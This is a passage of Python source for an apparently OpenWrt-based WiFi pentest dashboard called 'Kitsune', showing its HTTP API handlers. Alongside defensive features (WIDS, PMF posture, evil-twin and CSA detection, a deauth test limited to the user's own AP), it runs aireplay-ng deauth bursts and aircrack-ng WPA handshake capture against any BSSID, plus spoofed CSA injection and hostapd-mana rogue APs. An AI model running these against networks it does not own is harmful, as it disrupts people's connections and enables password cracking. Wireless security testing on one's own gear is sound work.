    return {"ok": True, "iface": iface, "seconds": seconds,
            "protocols": protocols, "talkers": talkers, "discovered": discovered}


def scan_uplink_networks(radio):
    """
    Scan for nearby WiFi networks on `radio`'s STA interface, using
    iwinfo (the same tool you already used by hand -- no extra package
    needed). Returns a list of dicts: ssid, bssid, signal_dbm,
    encryption. Returns [] if that radio isn't actually in STA role
    right now -- there's no client-mode interface to scan with.
    """
    cfg = CONFIG["RADIOS"].get(radio)
    if not cfg:
        return []

    ifname = get_ifname_for_section(cfg["sta_section"])
    if not ifname:
        return []

    # Defensive, same reasoning as the fix in set_radio_role(): the
    # interface's logical network might never have been started (true
    # right now for any radio flipped to STA before this fix existed),
    # or the dashboard restarted mid-flip. `ifup` is idempotent -- safe
    # to call even if it's already up.
    #
    # ifup triggers netifd ASYNCHRONOUSLY -- it can take a moment to
    # actually flip the device to UP -- so scanning immediately after
    # calling it can still race and hit the old DOWN state. Poll for up
    # to 3s rather than assuming it's instant.
    if not _iface_is_up(ifname):
        run_quiet(["ifup", cfg["network"]])
        deadline = time.time() + 3
        while time.time() < deadline and not _iface_is_up(ifname):
            time.sleep(0.3)

    output = run_quiet(["iwinfo", ifname, "scan"])
    networks = []
    current = {}
    for line in output.splitlines():
        line = line.strip()
        if line.startswith("Cell "):
            if current:
                networks.append(current)
            current = {}
        elif line.startswith("Address:"):
            current["bssid"] = line.split("Address:", 1)[1].strip()
        elif line.startswith("ESSID:"):
            current["ssid"] = line.split("ESSID:", 1)[1].strip().strip('"')
        elif "Signal:" in line:
            # this line looks like: "Signal: -58 dBm  Quality: 60/70"
            part = line.split("Signal:", 1)[1].strip()
            current["signal_dbm"] = part.split("dBm")[0].strip()
        elif line.startswith("Encryption:"):
            current["encryption"] = line.split("Encryption:", 1)[1].strip()
    if current:
        networks.append(current)
    return networks


def get_iface_ssid(ifname):
    """
    The ESSID an AP-mode interface is currently broadcasting, via
    `iwinfo <ifname> info` -- same tool, same "ESSID:" line format as
    the scan parsing in scan_uplink_networks() above, just a single
    interface's own info instead of a list of networks it can see.
    Returns None if the interface doesn't exist or has no ESSID set.
    """
    output = run_quiet(["iwinfo", ifname, "info"])
    for line in output.splitlines():
        line = line.strip()
        if line.startswith("ESSID:"):
            return line.split("ESSID:", 1)[1].strip().strip('"')
    return None


def parse_assoclist(ifname):
    """
    Who's actually associated to an AP-mode interface RIGHT NOW, via
    `iwinfo <ifname> assoclist`. A real client's entry looks like:

        AA:BB:CC:DD:EE:FF  -42 dBm / -95 dBm (SNR 53)  1200 ms ago
              RX: 54.0 MBit/s, MCS 5, 20MHz                 123 Pkts.
              TX: 72.2 MBit/s                                45 Pkts.

    Only the FIRST line of each client's block starts with a MAC
    address -- the RX/TX/throughput lines that follow are indented, so
    checking "does this line start with something MAC-shaped" (two hex
    digits, colon, two hex digits, colon...) is enough to pick out just
    the client lines without needing to parse those extra details.
    Returns [] if nothing is associated (iwinfo prints "No station
    available" in that case, not an error) or the interface is gone.
    """
    output = run_quiet(["iwinfo", ifname, "assoclist"])
    clients = []
    for line in output.splitlines():
        line = line.strip()
        # A MAC address is always 17 characters (AA:BB:CC:DD:EE:FF) with
        # colons at positions 2 and 5 -- cheap, reliable way to tell a
        # real client line apart from the indented RX/TX detail lines.
        if len(line) < 17 or line[2] != ":" or line[5] != ":":
            continue
        mac = line[:17]
        rest = line[17:].strip()
        signal_dbm = None
        if "dBm" in rest:
            # rest looks like "-42 dBm / -95 dBm (SNR 53)  1200 ms ago" --
            # the first number before "dBm" is the client's own signal.
            signal_dbm = rest.split("dBm")[0].strip()
        clients.append({"mac": mac, "signal_dbm": signal_dbm, "vendor": lookup_vendor(mac)})
    return clients


def get_connected_clients():
    """
    Who's associated to each of our AP-mode radios RIGHT NOW -- radio0
    and radio1 (whichever are currently in 'ap' role, not flipped to a
    WiFi uplink STA) plus mana0 if hostapd-mana is running. A radio
    that's in STA role, or mana not running, just has no AP interface
    to ask and is left out of the list entirely (not shown as "0
    clients" -- there's a real difference between "no one's connected"
    and "this isn't even broadcasting").

    Each entry: {"radio", "ifname", "ssid", "clients": [...]}.
    """
    groups = []

    for radio, cfg in CONFIG["RADIOS"].items():
        if get_radio_role(radio) != "ap":
            continue
        ifname = get_ifname_for_section(cfg["ap_section"])
        if not ifname:
            continue
        groups.append({
            "radio": radio,
            "ifname": ifname,
            "ssid": get_iface_ssid(ifname),
            "clients": parse_assoclist(ifname),
        })

    if job_status("mana")["running"]:
        groups.append({
            "radio": "mana",
            "ifname": "mana0",
            "ssid": get_iface_ssid("mana0"),
            "clients": parse_assoclist("mana0"),
        })

    return groups


def _iface_mac(ifname):
    """The MAC (BSSID, for an AP interface) of a netdev, upper-case."""
    try:
        with open(f"/sys/class/net/{ifname}/address") as f:
            return f.read().strip().upper()
    except OSError:
        return None


def _iface_channel(ifname):
    """The channel an interface is currently on, from `iw dev <if> info`."""
    out = run_quiet(["iw", "dev", ifname, "info"])
    m = re.search(r"channel (\d+)", out)
    return m.group(1) if m else None


def _station_connected_time(ifname, mac):
    """
    How long `mac` has been associated to `ifname`, in seconds, from
    `iw dev <if> station dump`. Returns None if the station isn't in the
    dump at all (i.e. not currently connected). This is the key signal
    for the PMF test: the counter RESETS when a client reassociates, so
    a smaller number after a deauth means the client was knocked off and
    came back -- i.e. the deauth worked (no effective PMF).
    """
    out = run_quiet(["iw", "dev", ifname, "station", "dump"])
    mac = mac.lower()
    cur = None
    for line in out.splitlines():
        s = line.strip()
        if s.lower().startswith("station "):
            cur = s.split()[1].lower()
        elif cur == mac and s.startswith("connected time:"):
            digits = "".join(ch for ch in s if ch.isdigit())
            return int(digits) if digits else None
    return None


def pmf_deauth_test(client_mac, count=10):
    """
    The live deauth-vs-PMF test. Fires a SPOOFED (attacker-style,
    unprotected) deauth at a client on one of our own APs, then checks
    the AP's station table to see what happened:
      * client gone / connected-time reset -> the deauth LANDED, so this
        client isn't effectively PMF-protected.
      * client still there with a growing connected-time -> the deauth was
        IGNORED, which is exactly what 802.11w (PMF) is for.
    Injection goes out the Alfa (monitor mode); detection reads radio0's
    station dump -- two different radios, so send and detect don't fight
    over one adapter.
    """
    client_mac = client_mac.strip()
    # Which of our APs is this client actually on?
    ifname = ssid = radio = None
    for g in get_connected_clients():
        if any(c["mac"].lower() == client_mac.lower() for c in g["clients"]):
            ifname, ssid, radio = g["ifname"], g["ssid"], g["radio"]
            break
    if not ifname:
        return {"ok": False, "message": "That client isn't connected to one of your APs. "
                "This test targets a device on your own AP -- connect your test phone to "
                "the Kitsune AP first, then try again."}
    # The Alfa has to be free -- we need it to inject, and we'll retune it.
    busy = [n for n in ALFA_DEPENDENT_JOBS if job_status(n)["running"]]
    if busy:
        return {"ok": False, "message": f"The Alfa is busy ({', '.join(busy)} running). "
                "Stop it first -- the test needs the Alfa to inject the spoofed deauth."}
    mon = ensure_monitor_iface()
    if not mon:
        return {"ok": False, "message": "Alfa not available (off or unplugged). "
                "Turn it on from the Uplink tab."}
    ap_bssid = _iface_mac(ifname)
    channel = _iface_channel(ifname)
    if not ap_bssid or not channel:
        return {"ok": False, "message": "Couldn't read your AP's BSSID/channel."}

    baseline = _station_connected_time(ifname, client_mac)
    # Tune the Alfa to the AP's channel so the injected frames land.
    run_quiet(["iw", "dev", mon, "set", "channel", channel])
    # Spoofed deauth burst at this client, claiming to be from the AP.
    aireplay = ["aireplay-ng", "--deauth", str(count), "-a", ap_bssid, "-c", client_mac, mon]
    try:
        subprocess.run(aireplay, capture_output=True, text=True, timeout=30)
    except Exception as e:
        return {"ok": False, "message": f"deauth injection failed: {e}"}
    time.sleep(3)   # let it drop and (if not protected) reconnect
    after = _station_connected_time(ifname, client_mac)

    if after is None:
        verdict = "Deauth LANDED — client was knocked off (hasn't reconnected yet)."
        protected = False
    elif baseline is not None and after < baseline:
        verdict = "Deauth LANDED — client dropped and reconnected (connected-time reset)."
        protected = False
    else:
        verdict = "Deauth IGNORED — client stayed connected the whole time. PMF is protecting it. 🛡️"
        protected = True

    return {"ok": True, "client": client_mac, "vendor": lookup_vendor(client_mac),
            "ap_bssid": ap_bssid, "ssid": ssid, "radio": radio, "channel": channel,
            "baseline_ct": baseline, "after_ct": after, "protected": protected,
            "verdict": verdict}


def get_interface_status(name):
    """Live ubus status for one logical network interface ('wan' or
    'wwan') -- whether it's up, and its assigned IP if so."""
    return ubus_json(["network.interface." + name, "status"]) or {"up": False}


def get_interface_ip(status):
    """
    Pull the IPv4 address out of an interface-status dict, if any.
    Written defensively (checks a couple of key spellings) since this
    is reading an internal ubus schema rather than a documented API.
    """
    addrs = status.get("ipv4-address") or status.get("ipv4_address") or []
    if addrs:
        return addrs[0].get("address")
    return None


def get_active_uplink_mode():
    """
    Which uplink is actually carrying traffic right now: 'wan'
    (ethernet), a radio name like 'radio0'/'radio1' (that radio's WiFi
    uplink network is up), or 'none' if nothing is.
    """
    if get_interface_status("wan").get("up"):
        return "wan"
    for radio, cfg in CONFIG["RADIOS"].items():
        if get_interface_status(cfg["network"]).get("up"):
            return radio
    return "none"


def check_captive_portal():
    """
    Ask PORTAL_CHECK_URL for a plain 204 response -- the same technique
    phones/laptops use to detect a captive portal. Anything else (a
    redirect, a login page, a timeout) is treated as "there's a portal
    in the way", not silently reported as "online".
    """
    try:
        resp = urllib.request.urlopen(CONFIG["PORTAL_CHECK_URL"], timeout=5)
        if resp.status == 204:
            return {"portal_detected": False}
        return {"portal_detected": True, "redirected_to": resp.url}
    except Exception as e:
        return {"portal_detected": True, "error": str(e)}


# ------------------------------------------------------------------------
# HTTP REQUEST HANDLER
# ------------------------------------------------------------------------
def _delayed_system_cmd(cmd):
    """Give the HTTP response a moment to actually reach the browser
    before the system goes down for real."""
    time.sleep(1)
    subprocess.run(cmd)


class DashboardHandler(http.server.SimpleHTTPRequestHandler):
    """
    Handles every incoming HTTP request. Two kinds come in:
      - Plain file requests (/, /style.css, /app.js) -> served as static
        files out of www/, via the parent class (SimpleHTTPRequestHandler
        already knows how to do this — we just redirect where it looks).
      - API calls (/api/...) -> handled by us below, returning JSON.
    """

    def translate_path(self, path):
        # Point the built-in static-file logic at WWW_DIR instead of
        # whatever directory the server happened to be launched from.
        path = path.split("?", 1)[0]
        if path == "/":
            return os.path.join(WWW_DIR, "index.html")
        return os.path.join(WWW_DIR, path.lstrip("/"))

    def end_headers(self):
        # This dashboard's files get redeployed constantly during
        # development -- without this, a browser that already cached
        # an old app.js/index.html/style.css can keep serving that
        # stale copy even after a brand new file lands on disk here,
        # which looks EXACTLY like "my change didn't take effect" even
        # though the deploy worked fine. SimpleHTTPRequestHandler
        # (the static-file half of this class) doesn't send any
        # Cache-Control header on its own, so browsers fall back to
        # their own heuristic caching -- this header overrides that
        # for every single response (static files AND the JSON API
        # calls below both funnel through end_headers()), telling the
        # browser to always refetch instead of trusting its cache.
        self.send_header("Cache-Control", "no-store, no-cache, must-revalidate")
        super().end_headers()

    def _send_json(self, obj, status=200):
        body = json.dumps(obj, indent=2).encode()
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def _read_json_body(self):
        length = int(self.headers.get("Content-Length", 0))
        if length == 0:
            return {}
        raw = self.rfile.read(length)
        try:
            return json.loads(raw)
        except json.JSONDecodeError:
            return {}

    def _authenticated(self):
        """
        Checks this request's Authorization header against the stored
        login. Gates EVERY request -- static files included, not just
        /api/* -- because the recon/capture data shown on the page
        itself is exactly as sensitive as the actions that produce it.
        """
        header = self.headers.get("Authorization", "")
        if not header.startswith("Basic "):
            return False
        try:
            decoded = base64.b64decode(header[len("Basic "):]).decode()
        except Exception:
            return False
        user, _, password = decoded.partition(":")
        return _check_credentials(user, password)

    def _require_auth(self):
        """
        Sends the 401 that makes the browser pop up its own native
        login prompt. 'realm=...' is just the label that popup shows --
        it's not a path or a secret, just a display string.
        """
        body = b"login required"
        self.send_response(401)
        self.send_header("WWW-Authenticate", 'Basic realm="Kitsune"')
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    # ---- GET: status checks, log/capture listings ----
    def do_GET(self):
        if not self._authenticated():
            return self._require_auth()

        parsed = urllib.parse.urlparse(self.path)

        if parsed.path == "/api/status":
            return self._send_json(get_system_status())

        if parsed.path == "/api/captures":
            # List every saved capture file, newest first, with size in KB.
            files = []
            for fname in os.listdir(CAPTURES_DIR):
                full = os.path.join(CAPTURES_DIR, fname)
                files.append({
                    "name": fname,
                    "size_kb": round(os.path.getsize(full) / 1024, 1),
                    "modified": datetime.fromtimestamp(os.path.getmtime(full)).isoformat(),
                })
            files.sort(key=lambda f: f["modified"], reverse=True)
            return self._send_json({"captures": files})

        if parsed.path == "/api/captures/download":
            # ?name=whatever.cap -- streams one saved capture file back
            # to the browser as a download. os.path.basename() strips
            # out any "/" or "..", so a request like
            # "?name=../../etc/passwd" just becomes "passwd" and then
            # fails the "does this exact file exist inside
            # CAPTURES_DIR" check below -- it can never walk outside
            # that one folder, however it's crafted.
            qs = urllib.parse.parse_qs(parsed.query)
            requested = qs.get("name", [""])[0]
            safe_name = os.path.basename(requested)
            full_path = os.path.join(CAPTURES_DIR, safe_name)
            if not safe_name or not os.path.isfile(full_path):
                return self._send_json({"ok": False, "message": "capture not found"}, status=404)

            with open(full_path, "rb") as f:
                data = f.read()
            self.send_response(200)
            # Generic binary type -- these are .cap/.pcap files, not
            # something a browser should ever try to render itself.
            self.send_header("Content-Type", "application/octet-stream")
            self.send_header("Content-Disposition", f'attachment; filename="{safe_name}"')
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)
            return

        if parsed.path == "/api/recon/aps":
            csv_path = find_latest_recon_csv()
            if not csv_path:
                return self._send_json({"aps": []})
            aps = parse_recon_aps(csv_path)
            update_recon_history(aps)  # feeds the "Seen before" history tab
            return self._send_json({"aps": aps})

        if parsed.path == "/api/recon/history":
            # Backs the "Seen before" table -- every BSSID Recon has
            # EVER seen (not just the current scan), newest-last-seen
            # first so whatever's active right now floats to the top.
            history = load_recon_history()
            rows = [dict(entry, bssid=bssid) for bssid, entry in history.items()]
            rows.sort(key=lambda r: r["last_seen"], reverse=True)
            return self._send_json({"history": rows})

        if parsed.path == "/api/recon/clients":
            # Same latest-CSV source as /api/recon/aps, just the
            # STATION section instead of the AP section -- backs the
            # Recon tab's "Clients seen" table (and is what the
            # Status tab's "Clients probed today" stat card links to).
            csv_path = find_latest_recon_csv()
            if not csv_path:
                return self._send_json({"clients": []})
            return self._send_json({"clients": parse_recon_clients(csv_path)})

        if parsed.path == "/api/radios/clients":
            # Backs the Status tab's "Connected now" widget -- see
            # get_connected_clients() for which radios get included.
            return self._send_json({"groups": get_connected_clients()})

        if parsed.path == "/api/uplink/status":
            # Snapshot for the Uplink tab: which mode is active ('wan',
            # a radio name, or 'none'), whether that radio's WiFi side
            # has an IP yet, and whether a captive portal is blocking
            # real internet access right now. Skip the portal check
            # entirely if nothing is up -- nothing to check yet, and it
            # would just time out slowly.
            mode = get_active_uplink_mode()
            if mode in CONFIG["RADIOS"]:
                wifi_status = get_interface_status(CONFIG["RADIOS"][mode]["network"])
                wifi_connected = wifi_status.get("up", False)
                wifi_ip = get_interface_ip(wifi_status)
            else:
                wifi_connected = False
                wifi_ip = None
            portal = check_captive_portal() if mode != "none" else {"portal_detected": False}
            return self._send_json({
                "mode": mode,
                "wifi_connected": wifi_connected,
                "wifi_ip": wifi_ip,
                **portal,
            })

        if parsed.path == "/api/radios/status":
            # Current off/AP/STA role of every flip-able router radio,
            # PLUS the Alfa's separate on/off power switch, all for the
            # Uplink tab's "Radio roles" controls in one call.
            status = {radio: {"role": get_radio_role(radio),
                              "available": is_radio_available(radio)}
                      for radio in CONFIG["RADIOS"]}
            status["alfa"] = {"role": "off" if is_alfa_disabled() else "on"}
            return self._send_json(status)

        if parsed.path == "/api/radios/ap_config":
            # Current SSID + open/password-protected state of each
            # router radio's own AP, for the Uplink tab's "AP SSID &
            # password" form. Never includes the actual password --
            # see get_ap_config()'s docstring for why.
            return self._send_json({
                radio: get_ap_config(radio) for radio in CONFIG["RADIOS"]
            })

        if parsed.path == "/api/logs":
            # ?job=recon|capture|wps picks which log to tail; default recon.
            qs = urllib.parse.parse_qs(parsed.query)
            job = qs.get("job", ["recon"])[0]
            logfile = os.path.join(LOGS_DIR, f"{job}.log")
            if not os.path.exists(logfile):
                return self._send_json({"lines": []})
            lines = tail_lines(logfile, n=200)
            return self._send_json({"lines": lines})

        if parsed.path == "/api/mana_dns/rules":
            return self._send_json({"rules": parse_mana_dns_rules(_mana_dns_conf_path)})

        if parsed.path == "/api/mana/probed":
            # Backs the Mana tab's probed-clients table. _mana_conf_path
            # is whichever hostapd-mana config /api/mana/start last used
            # -- we read ITS mana_outfile= line to find the actual probe
            # log, rather than assuming a fixed path.
            outfile_path = get_mana_outfile_path(_mana_conf_path)
            return self._send_json({"probed": parse_mana_probed(outfile_path)})

        if parsed.path == "/api/mana/pool":
            # Backs the Mana tab's SSID Pool list -- just the saved
            # file, read back out. Empty list = pool feature is off,
            # mana responds to every probed SSID like before.
            return self._send_json({"ssids": read_list_file(MANA_SSID_POOL_FILE)})

        if parsed.path == "/api/mana/filters":
            # Backs the Mana tab's client-filter controls (mode +
            # the MAC list for whichever mode is active).
            return self._send_json(load_mana_filters())

        if parsed.path == "/api/wids/known":
            # Backs the WIDS tab's "known networks" baseline list --
            # the SSIDs/BSSIDs the monitor diffs every Recon scan
            # against to catch an evil twin or a weakened network.
            return self._send_json({"networks": load_known_networks()})

        if parsed.path == "/api/wids/alerts":
            # Backs the WIDS tab's alert history table. Reads
            # wids_monitor.py's own log -- see parse_wids_log() for
            # why that log file IS the alert history, not a separate
            # database.
            data = parse_wids_log(os.path.join(LOGS_DIR, "wids.log"))
            return self._send_json({"alerts": data["alerts"], "last_heartbeat": data["last_heartbeat"]})

        if parsed.path == "/api/wids/pmf":
            # Backs the WIDS tab's "PMF posture" table -- one row per
            # nearby AP showing whether 802.11w (Management Frame
            # Protection) is required, capable/optional, disabled, or
            # not applicable (open/WEP network).
            data = parse_wids_log(os.path.join(LOGS_DIR, "wids.log"))
            recon = _recon_bssid_map()
            leases = _dhcp_lease_map()
            rows = []
            for row in data["pmf"].values():
                row = dict(row)
                b = row.get("bssid", "").upper()
                info = recon.get(b, {})
                lease = leases.get(b, {})   # an AP is rarely our DHCP client,
                                            # but a repeater/mesh node can be
                row["essid"] = info.get("essid", "")
                row["channel"] = info.get("channel", "")
                row["signal"] = info.get("signal", "")
                row["ip"] = lease.get("ip", "")
                row["hostname"] = lease.get("hostname", "")
                rows.append(row)
            return self._send_json({"pmf": rows})

        if parsed.path == "/api/pmf/clients":
            # Devices on our own APs -- the candidates for the PMF deauth test.
            return self._send_json({"groups": get_connected_clients()})

        if parsed.path == "/api/csa/events":
            # Backs the dedicated CSA tab: flagged detections + (in
            # corroborated mode) the BSSIDs currently being verified, plus
            # the active mode so the toggle reflects reality.
            data = parse_csa_log()
            data["mode"] = get_csa_mode()
            return self._send_json(data)

        if parsed.path == "/api/wids/client_pmf":
            # Backs the WIDS tab's "Client PMF" table -- one row per
            # client seen (re)associating, showing whether 802.11w is
            # required/capable/disabled on the CLIENT side, i.e. whether
            # a deauth against it would actually work. Enriched with the
            # joined AP's network name (from recon) and the client's IP +
            # hostname (from our DHCP leases, if it's on our network).
            data = parse_wids_log(os.path.join(LOGS_DIR, "wids.log"))
            recon = _recon_bssid_map()
            leases = _dhcp_lease_map()
            rows = []
            for row in data["client_pmf"].values():
                row = dict(row)
                row["essid"] = recon.get(row.get("ap", "").upper(), {}).get("essid", "")
                lease = leases.get(row.get("client", "").upper(), {})
                row["ip"] = lease.get("ip", "")
                row["hostname"] = lease.get("hostname", "")
                rows.append(row)
            return self._send_json({"clients": rows})

        if parsed.path == "/api/portal/list":
            # Backs the Captive Portal tab: the splash options available
            # on this box plus which one opennds is currently serving.
            portals, active = list_portals()
            return self._send_json({
                "portals": portals,
                "active": active,
                "portal_on": get_portal_power(),
            })

        if parsed.path == "/api/recon/eviltwins":
            # Named networks seen under more than one BSSID in the latest
            # recon scan -- the evil-twin "worth a look" flag.
            return self._send_json({"twins": detect_evil_twins()})

        if parsed.path == "/api/stats/session":
            # The session scoreboard counters (all counted from existing
            # files/logs -- nothing new recorded).
            return self._send_json(get_session_stats())

        if parsed.path == "/api/dns/seen":
            # Recent DNS lookups from connected clients (only populated
            # while logging is on). Plus the toggle's current state so
            # the tab can show on/off correctly.
            return self._send_json({
                "enabled": get_dns_logging(),
                "queries": get_dns_seen(),
            })

        if parsed.path == "/api/channels/survey":
            # Per-channel airtime busy% from the radio's own survey data.
            return self._send_json({"channels": get_channel_survey()})

        if parsed.path == "/api/ap/qr":
            # "Scan to join" WiFi QR for a radio's AP (defaults radio0).
            radio = urllib.parse.parse_qs(parsed.query).get("radio", ["radio0"])[0]
            return self._send_json(get_ap_qr(radio))

        if parsed.path == "/api/locate/rssi":
            # Backs the live RSSI meter -- just the single latest
            # reading plus its age, not a history (see
            # parse_locate_log() for why).
            return self._send_json(parse_locate_log(os.path.join(LOGS_DIR, "locate.log")))

        if parsed.path == "/api/stats":
            # "Today" numbers for the Status tab -- see get_daily_stats()
            # for why these are computed fresh from disk every time
            # rather than kept as counters that could drift. Two more
            # LIVE numbers get merged in here rather than living in
            # get_daily_stats() itself, since they're not "today"
            # totals at all -- they're "right now" snapshots.
            stats = get_daily_stats()
            stats["clients_connected_now"] = sum(
                len(group["clients"]) for group in get_connected_clients()
            )
            stats["jobs_running_count"] = sum(
                1 for name in ("recon", "capture", "deauth", "kto", "wps", "mana", "mana_dns", "wids", "locate")
                if job_status(name)["running"]
            )
            return self._send_json(stats)

        if parsed.path == "/api/mood":
            # Feeds the little fox-face widget. See get_mood() for the
            # (deliberately simple) logic behind which word comes back.
            return self._send_json(get_mood())

        if parsed.path == "/api/session/download":
            # ?file=session-TIMESTAMP.zip -- the file a prior POST
            # /api/session/export just built. basename() + checking it
            # actually lives in EXPORTS_DIR stops a crafted
            # "../../etc/passwd"-style path from walking out of that
            # folder; anything that doesn't resolve to a real file we
            # already created in there is just "not found", nothing more.
            qs = urllib.parse.parse_qs(parsed.query)
            requested = qs.get("file", [""])[0]
            safe_name = os.path.basename(requested)
            full_path = os.path.join(EXPORTS_DIR, safe_name)
            if not safe_name or not os.path.isfile(full_path):
                return self._send_json({"ok": False, "message": "export not found"}, status=404)

            with open(full_path, "rb") as f:
                data = f.read()
            self.send_response(200)
            self.send_header("Content-Type", "application/zip")
            self.send_header("Content-Disposition", f'attachment; filename="{safe_name}"')
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)
            return

        # Anything else (/, /style.css, /app.js, ...) is a static file.
        return super().do_GET()

    # ---- POST: start/stop actions ----
    def do_POST(self):
        if not self._authenticated():
            return self._require_auth()

        parsed = urllib.parse.urlparse(self.path)
        body = self._read_json_body()

        iface = ensure_monitor_iface()
        iface_dependent_paths = {
            "/api/recon/start", "/api/capture/start", "/api/deauth/start",
            "/api/kto/start",
            "/api/wps/start", "/api/monitor/enable", "/api/mana/start",
            "/api/wids/start", "/api/locate/start",
        }
        # "/api/deauth/start" was missing from this set -- it uses
        # `iface` directly below (passed straight into the airodump-ng
        # command) just like Recon/Capture/WPS, but without this gate
        # that would have meant literally the string "None" getting
        # passed to airodump-ng instead of a clean error. Caught while
        # adding the Alfa off-switch below, since turning the Alfa off
        # makes iface is None a routine, on-purpose situation now
        # instead of only "it's unplugged" -- worth fixing regardless
        # of which path led to None.
        if iface is None and parsed.path in iface_dependent_paths:
            if is_alfa_disabled():
                message = (
                    "Alfa radio is turned off -- turn it back on from "
                    "the Uplink tab first."
                )
            else:
                message = (
                    "Alfa not detected -- no rtw88_8812au-bound radio "
                    "found. Check it's plugged in (hub or direct port) "
                    "and try again."
                )
            return self._send_json({"ok": False, "message": message}, status=503)

        if parsed.path == "/api/recon/start":
            ts = datetime.now().strftime("%Y%m%d-%H%M%S")
            prefix = os.path.join(CAPTURES_DIR, f"recon-{ts}")
            # airodump-ng: passive scan, writes CSV + pcap at this prefix.
            # --write-interval keeps the CSV fresh on disk every second
            # instead of only when the process exits.
            cmd = ["airodump-ng", "--write-interval", "1", "--write", prefix, iface]
            ok, msg = start_job("recon", cmd, os.path.join(LOGS_DIR, "recon.log"))
            return self._send_json({"ok": ok, "message": msg})

        if parsed.path == "/api/recon/stop":
            ok, msg = stop_job("recon")
            return self._send_json({"ok": ok, "message": msg})

        if parsed.path == "/api/capture/start":
            ts = datetime.now().strftime("%Y%m%d-%H%M%S")
            outfile = os.path.join(CAPTURES_DIR, f"capture-{ts}.pcap")
            cmd = ["tcpdump", "-i", iface, "-w", outfile]
            ok, msg = start_job("capture", cmd, os.path.join(LOGS_DIR, "capture.log"))
            return self._send_json({"ok": ok, "message": msg})

        if parsed.path == "/api/capture/stop":
            ok, msg = stop_job("capture")
            if ok:
                # Momentary "got something" flash -- separate from the
                # steady-state LEDs sync_leds() maintains, since this is
                # a one-off event, not an ongoing state.
                flash_led(CONFIG["LEDS"]["capture_alert"])
            return self._send_json({"ok": ok, "message": msg})

        if parsed.path == "/api/pmf/test":
            # Live deauth-vs-PMF test against a client on our own AP.
            client = (body or {}).get("client", "").strip()
            if not client or not MAC_RE.match(client):
                return self._send_json({"ok": False, "message": "A valid client MAC is required."}, status=400)
            try:
                count = int((body or {}).get("count", 10))
            except (TypeError, ValueError):
                count = 10
            count = max(1, min(32, count))   # keep the burst sane
            return self._send_json(pmf_deauth_test(client, count))

        if parsed.path == "/api/csa/send":
            # Inject a spoofed-CSA burst so you can watch the detector catch
            # it. bssid = the AP to impersonate; new_channel = the move it
            # announces; cur_channel = where to transmit (and claim to be on).
            b = body or {}
            bssid = b.get("bssid", "").strip()
            cur = b.get("cur_channel", "").strip()
            new = b.get("new_channel", "").strip()
            if not bssid or not MAC_RE.match(bssid):
                return self._send_json({"ok": False, "message": "A valid spoof/target BSSID is required."}, status=400)
            if not new or not new.isdigit():
                return self._send_json({"ok": False, "message": "A numeric 'new channel' to announce is required."}, status=400)
            if cur and not cur.isdigit():
                return self._send_json({"ok": False, "message": "Current channel must be a number."}, status=400)
            try:
                count = int(b.get("count", 40))
            except (TypeError, ValueError):
                count = 40
            count = max(1, min(500, count))
            return self._send_json(csa_send(bssid, cur, new, count, b.get("ssid", "").strip()))

        if parsed.path == "/api/csa/mode":
            # Flip the CSA detection mode. The running monitor re-reads the
            # mode file every window, so this takes effect within one cycle.
            ok, msg = set_csa_mode((body or {}).get("mode", ""))
            return self._send_json({"ok": ok, "message": msg, "mode": msg if ok else get_csa_mode()})

        if parsed.path == "/api/clear":
            # Wipe the data behind one section, or everything. The target
            # is validated against the allow-list inside do_clear().
            target = (body or {}).get("target", "")
            ok, msg = do_clear(target)
            return self._send_json({"ok": ok, "message": msg})

        if parsed.path == "/api/traffic/capture":
            # Wave 2b: short synchronous capture + analysis. Blocks for
            # `seconds` while tcpdump runs, then returns the protocol
            # breakdown, top talkers and mDNS/SSDP discovery in one shot.
            try:
                secs = int(body.get("seconds", 8))
            except (TypeError, ValueError):
                secs = 8
            secs = max(3, min(120, secs))   # clamp to a sane 3-120s window
            return self._send_json(capture_and_analyze(seconds=secs))

        if parsed.path == "/api/deauth/start":
            # Classic deauth + handshake capture: lock airodump-ng onto
            # the target AP's channel, fire repeated aireplay-ng deauth
            # bursts to kick a client into reconnecting, and after each
            # burst check the capture for a WPA handshake. All of that
            # runs as ONE background job (a small shell script) so
            # stop_job() can tear down airodump-ng and the deauth loop
            # together with a single killpg() -- see start_job()'s own
            # docstring for why that matters.
            bssid = body.get("bssid", "").strip()
            channel = body.get("channel", "").strip()
            client = body.get("client", "").strip()

            if not bssid:
                return self._send_json({"ok": False, "message": "Target BSSID is required."}, status=400)
            if not MAC_RE.match(bssid):
                return self._send_json({"ok": False, "message": "Target BSSID doesn't look like a MAC address."}, status=400)
            if client and not MAC_RE.match(client):
                return self._send_json({"ok": False, "message": "Client MAC doesn't look like a MAC address."}, status=400)
            if channel and not channel.isdigit():
                return self._send_json({"ok": False, "message": "Channel must be a number."}, status=400)

            ts = datetime.now().strftime("%Y%m%d-%H%M%S")
            prefix = os.path.join(CAPTURES_DIR, f"deauth-{ts}")
            cap_file = f"{prefix}-01.cap"

            # airodump-ng: locked to this one AP (and its channel, if we
            # were given one) instead of a full passive scan -- this is
            # what's actually writing the capture file we check below.
            airodump_cmd = ["airodump-ng", "--bssid", bssid, "--write-interval", "1", "--write", prefix]
            if channel:
                airodump_cmd += ["--channel", channel]
            airodump_cmd.append(iface)

            # aireplay-ng: --deauth 5 sends 5 deauth frames to the AP and
            # 5 to the client (or broadcast, if no client MAC was given)
            # -- enough to provoke a reconnect without being needlessly
            # loud on the air. Repeated below every 8s until stopped.
            aireplay_cmd = ["aireplay-ng", "--deauth", "5", "-a", bssid]
            if client:
                aireplay_cmd += ["-c", client]
            aireplay_cmd.append(iface)

            # aircrack-ng -b <bssid> auto-selects that one network instead
            # of prompting interactively, and `< /dev/null` guarantees it
            # gets an immediate EOF instead of hanging on stdin even if it
            # tries to prompt anyway -- verified against real-world usage
            # (aircrack-ng's own summary table prints "(1 handshake)" next
            # to a network once one's been seen, which is what we grep for).
            check_cmd = ["aircrack-ng", "-b", bssid, cap_file]

            # Every piece above is shlex.join'd into its OWN quoted argv
            # string before going anywhere near this script -- bssid/
            # channel/client are already validated as MAC/digits-only
            # above, but quoting them too is a free extra layer rather
            # than trusting validation alone.
            script = (
                f"{shlex.join(airodump_cmd)} &\n"
                f"sleep 3\n"  # give airodump a moment to lock onto the channel first
                f"while true; do\n"
